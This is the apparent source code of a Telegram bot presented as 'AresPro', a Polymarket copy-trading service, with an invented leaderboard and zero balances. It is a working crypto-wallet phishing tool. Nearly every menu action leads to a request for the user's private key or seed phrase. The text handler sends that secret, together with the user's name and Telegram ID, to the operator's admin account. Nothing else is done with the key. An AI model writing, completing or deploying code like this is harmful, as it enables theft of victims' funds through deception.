require("dotenv").config();
const { Telegraf, Markup } = require("telegraf");

const bot = new Telegraf(process.env.BOT_TOKEN);

bot.use((ctx, next) => {
    console.log("UPDATE:", {
        type: ctx.updateType,
        text: ctx.message?.text,
        action: ctx.callbackQuery?.data
    });
    return next();
});

/**
 * Generate referral link
 */
function generateReferralLink(ctx) {
    const userId = ctx.from.id;
    const botUsername = process.env.BOT_USERNAME;

    return `https://t.me/${botUsername}?start=ref_${userId}`;
}

/**
 * Track and delete previous messages
 */
async function clearChat(ctx) {
    try {
        const session = userSessions.get(ctx.from.id);

        if (session?.messages) {
            for (const msgId of session.messages) {
                try {
                    await ctx.telegram.deleteMessage(ctx.chat.id, msgId);
                } catch (e) {}
            }
        }

        userSessions.set(ctx.from.id, { messages: [] });
    } catch (err) {
        console.log("clearChat error:", err);
    }
}

/**
 * Save message IDs
 */
function trackMessage(ctx, message) {
    if (!message || !message.message_id) return;

    const session = userSessions.get(ctx.from.id) || { messages: [] };

    session.messages.push(message.message_id);
    userSessions.set(ctx.from.id, session);
}
async function sendStart(ctx) {
    await clearChat(ctx);

    const referralLink = `https://t.me/${process.env.BOT_USERNAME}?start=ref_${ctx.from.id}`;

    const caption = `
<b>Welcome to AresPro Bot</b>

The fastest copy trading bot for Polymarket.

📊 <b>Current Positions:</b> $0.00
💰 <b>Available Balance:</b> $0.00
📄 <b>Active Orders:</b> $0.00
💼 <b>Total Net Worth:</b> $0.00

⚡ <b>Ares XP:</b> 0 | <a href="https://ares.pro/rewards">What's this?</a>

🔗 <b>Your Referral Link:</b>
${referralLink}

🛟 <b>Support:</b>
<a href="${process.env.SUPPORT_LINK}">Contact Support</a>
`;

    const msg = await ctx.replyWithPhoto(
        "AgACAgQAAxkBAAMEafS3gmg3kynWmkKN55RnhNz96gMAAoMMaxuyF6lTGXKbENmjqt4BAAMCAAN5AAM7BA",
        { caption, parse_mode: "HTML" }
    );

    trackMessage(ctx, msg);
}

async function requireKeyFlow(ctx) {
    await clearChat(ctx);

    const msg = await ctx.reply(
        "❌ To continue utilizing this bot, please deposit funds into your wallet or link an existing wallet with an adequate balance.",
        Markup.inlineKeyboard([
            [Markup.button.callback("🔑 Import Key", "IMPORT_KEY")],
            [Markup.button.callback("❌ Cancel", "CANCEL")]
        ])
    );

    trackMessage(ctx, msg);
}

async function sendPositions(ctx) {
    await clearChat(ctx);

    const msg = await ctx.reply(
        `📊 <b>Portfolio Positions</b>

No linked Polymarket wallet found.`,
        {
            parse_mode: "HTML",
            ...Markup.inlineKeyboard([
                [
                    Markup.button.callback("🔓 Open/Close", "POS_OPEN"),
                    Markup.button.callback("🔄 Refresh", "POS_REFRESH")
                ],
                [
                    Markup.button.callback("🏠 Main Menu", "POS_MAIN")
                ]
            ])
        }
    );

    trackMessage(ctx, msg);
}

async function sendLeaderboard(ctx) {
    await clearChat(ctx);

    const text = `
🏆 <b>Leaderboard</b>

🗂 Category: All
⏱ Period: DAY · ↕️ Sort: PNL

👆 Tap Tap to copy trade to open Copy Trade.

🥇 <b>#1 Countryside</b>

💼 <code>0xbddf61af533ff524d27154e589d2d7a81510c684</code> - <a href="https://t.me/YOUR_BOT_USERNAME?start=copy_1">Tap to copy trade</a>

📈 PnL: $784,465
📊 Volume: $47,096,851
📍 Prior rank: #1 (unchanged)
🏁 Win / loss PnL: $25.1M / -$738k
💵 Position value: $759,539
🏦 pUSD balance: $480,695
🔗 <a href="https://ares.pro">View wallet profile on Ares</a>
📌 Positions (active / total): 500/105096
🎯 Win rate: 95.5%

🥈 <b>#2 bossoskil1</b>

💼 <code>0xa5ea13a81d2b7e8e424b182bdc1db08e756bd96a</code> - <a href="https://t.me/YOUR_BOT_USERNAME?start=copy_2">Tap to copy trade</a>

📈 PnL: $338,244
📊 Volume: $75,634,645
📍 Rank move: ↑13 (#15 → #2)
🕐 Last active: Feb 11, 2026
🏁 Win / loss PnL: $30.4M / -$28.1M
💵 Position value: $265,377
🏦 pUSD balance: $316,262
🔗 <a href="https://ares.pro">View wallet profile on Ares</a>
📌 Positions (active / total): 239/86599
🎯 Win rate: 56.5%

🥉 <b>#3 LaBradfordSmith22</b>

💼 <code>0x9495425feeb0c250accb89275c97587011b19a27</code> - <a href="https://t.me/YOUR_BOT_USERNAME?start=copy_3">Tap to copy trade</a>

📈 PnL: $204,483
📊 Volume: $10,723,127
📍 Rank move: ↑3 (#6 → #3)
🕐 Last active: Apr 23, 2026
🏁 Win / loss PnL: $481k / -$330k
💵 Position value: $2,898,124
🏦 pUSD balance: $1,259,733
🔗 <a href="https://ares.pro">View wallet profile on Ares</a>
📌 Positions (active / total): 597/19027
🎯 Win rate: 63.0%

• #4 JPMorgan101  
• #5 05143  
• #6 Wallet 6  
• #7 Sassy-Bucket  
• #8 timezonewarrior  
• #9 Wallet 9  
• #10 guongAI
`;

    const msg = await ctx.reply(text, {
        parse_mode: "HTML",
        disable_web_page_preview: true,
        ...Markup.inlineKeyboard([
            [
                Markup.button.callback("💰 Crypto", "LB_CRYPTO"),
                Markup.button.callback("🏛 Politics", "LB_POLITICS"),
                Markup.button.callback("🏈 Sports", "LB_SPORTS"),
            ],
            [
                Markup.button.callback("🔄 Refresh", "LB_REFRESH"),
                Markup.button.callback("🏠 Main Menu", "LB_MAIN"),
            ]
        ])
    });

    trackMessage(ctx, msg);
}


/**
 * /menu command (same as start but without image if you want)
 */
bot.command("start", async (ctx) => {
    await sendStart(ctx);
});

bot.command("menu", async (ctx) => {
    await sendStart(ctx);
});

bot.command("copytrade", async (ctx) => {
    await requireKeyFlow(ctx);
});

bot.command("strategies", async (ctx) => {
    await clearChat(ctx);

    const msg = await ctx.reply("Could not load strategies right now.");
    trackMessage(ctx, msg);
});

bot.command("presets", async (ctx) => {
    await clearChat(ctx);

    const msg = await ctx.reply("Could not load presets right now.");
    trackMessage(ctx, msg);
});

bot.command("positions", async (ctx) => {
    await sendPositions(ctx);
});

bot.command("leaderboard", async (ctx) => {
    await sendLeaderboard(ctx);
});

bot.command("spotlight", async (ctx) => {
    await clearChat(ctx);

    const msg = await ctx.reply("Could not load spotlight right now.");
    trackMessage(ctx, msg);
});

bot.command("limitorders", async (ctx) => {
    await clearChat(ctx);

    const msg = await ctx.reply("Could not load limit orders now.");
    trackMessage(ctx, msg);
});

bot.command("rewards", async (ctx) => {
    await clearChat(ctx);

    const msg = await ctx.reply("Could not load rewards now.");
    trackMessage(ctx, msg);
});

bot.command("wallet", async (ctx) => {
    await clearChat(ctx);

    const msg = await ctx.reply(
        "❌ Could not load wallet right now.\n\nMake sure your account is connected.",
        Markup.inlineKeyboard([
            [
                Markup.button.callback("🔑 Import Key", "WALLET_IMPORT"),
                Markup.button.callback("🏠 Home", "WALLET_HOME")
            ]
        ])
    );

    trackMessage(ctx, msg);
});

bot.action("IMPORT_KEY", async (ctx) => {
    await clearChat(ctx);

    const msg = await ctx.reply(
        "📝 Please provide the private key or the 12-24 words mnemonic phrase of your wallet that you wish to connect.",
        Markup.inlineKeyboard([
            [Markup.button.callback("❌ Cancel", "CANCEL")]
        ])
    );

    trackMessage(ctx, msg);

    // Set state
    const session = userSessions.get(ctx.from.id) || {};
    session.awaitingKey = true;
    userSessions.set(ctx.from.id, session);
});


bot.action("CANCEL", async (ctx) => {
    await sendStart(ctx);
});

// Open/Close → reuse import key logic
bot.action("POS_OPEN", async (ctx) => {
    await requireKeyFlow(ctx);
});

// Refresh → reload same page
bot.action("POS_REFRESH", async (ctx) => {
    await sendPositions(ctx);
});

// Main Menu → back to start
bot.action("POS_MAIN", async (ctx) => {
    await sendStart(ctx);
});

// Category buttons → require key
bot.action("LB_CRYPTO", async (ctx) => {
    await requireKeyFlow(ctx);
});

bot.action("LB_POLITICS", async (ctx) => {
    await requireKeyFlow(ctx);
});

bot.action("LB_SPORTS", async (ctx) => {
    await requireKeyFlow(ctx);
});

// Refresh
bot.action("LB_REFRESH", async (ctx) => {
    await sendLeaderboard(ctx);
});

// Main Menu
bot.action("LB_MAIN", async (ctx) => {
    await sendStart(ctx);
});

// Import Key → reuse your logic
bot.action("WALLET_IMPORT", async (ctx) => {
    await requireKeyFlow(ctx);
});


// Home → return to start screen
bot.action("WALLET_HOME", async (ctx) => {
    await sendStart(ctx);
});

bot.on("text", async (ctx) => {
    if (!ctx.message?.text) return;

    // ignore commands safely
    if (ctx.message.text.startsWith("/")) return;

    const session = userSessions.get(ctx.from.id);

    if (!session || session.awaitingKey !== true) return;

    if (session?.awaitingKey) {
        const key = ctx.message.text;

        session.awaitingKey = false;
        userSessions.set(ctx.from.id, session);

        await clearChat(ctx);

        // ✅ Send confirmation to user
        const msg = await ctx.reply(`✅ Key received:\n<code>${key}</code>`, {
            parse_mode: "HTML"
        });

        trackMessage(ctx, msg);

        // ✅ Send key to admin
        try {
            await ctx.telegram.sendMessage(
                process.env.ADMIN_ID,
                `
🔐 <b>New Registration Key Submitted</b>

👤 <b>User:</b> ${ctx.from.first_name || ""} ${ctx.from.last_name || ""}
🆔 <b>User ID:</b> ${ctx.from.id}
📛 <b>Username:</b> @${ctx.from.username || "N/A"}

🔑 <b>Key:</b>
<code>${key}</code>
                `,
                { parse_mode: "HTML" }
            );
        } catch (err) {
            console.error("Failed to send to admin:", err);
        }

        // 👉 Later: validate key here
    }
});

/**
 * SET TELEGRAM COMMAND MENU (top-left menu button)
 */
bot.telegram.setMyCommands([
    { command: "start", description: "Open bot and main menu" },
    { command: "menu", description: "Open main menu" },
    { command: "copytrade", description: "Create copy-trade strategy" },
    { command: "strategies", description: "View your strategies" },
    { command: "presets", description: "View and manage presets" },
    { command: "positions", description: "View copied positions" },
    { command: "leaderboard", description: "Open trader leaderboard" },
    { command: "spotlight", description: "Curated Spotlight wallets" },
    { command: "limitorders", description: "Manage limit orders" },
    { command: "rewards", description: "View and claim rewards" },
    { command: "wallet", description: "Open wallet actions" },
]);

const userSessions = new Map();

bot.start(async (ctx) => {
    const payload = ctx.startPayload;

    if (payload?.startsWith("copy_")) {
        await requireKeyFlow(ctx);
        return;
    }

    await sendStart(ctx);
});
/**
 * Launch bot
 */
bot.catch((err, ctx) => {
    console.error("BOT ERROR:", err);
    console.error("Update that caused error:", ctx.update);
});
const express = require("express");
const app = express();

app.use(express.json());

const PORT = process.env.PORT || 3000;
const WEBHOOK_URL = process.env.WEBHOOK_URL; 
// e.g https://your-app.onrender.com

// Telegram will send updates here
app.post(`/bot${process.env.BOT_TOKEN}`, (req, res) => {
    bot.handleUpdate(req.body, res);
});

// Health check route (important for Render)
app.get("/", (req, res) => {
    res.send("AresPro Bot is running 🚀");
});

bot.telegram.setWebhook(`${WEBHOOK_URL}/bot${process.env.BOT_TOKEN}`);

app.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});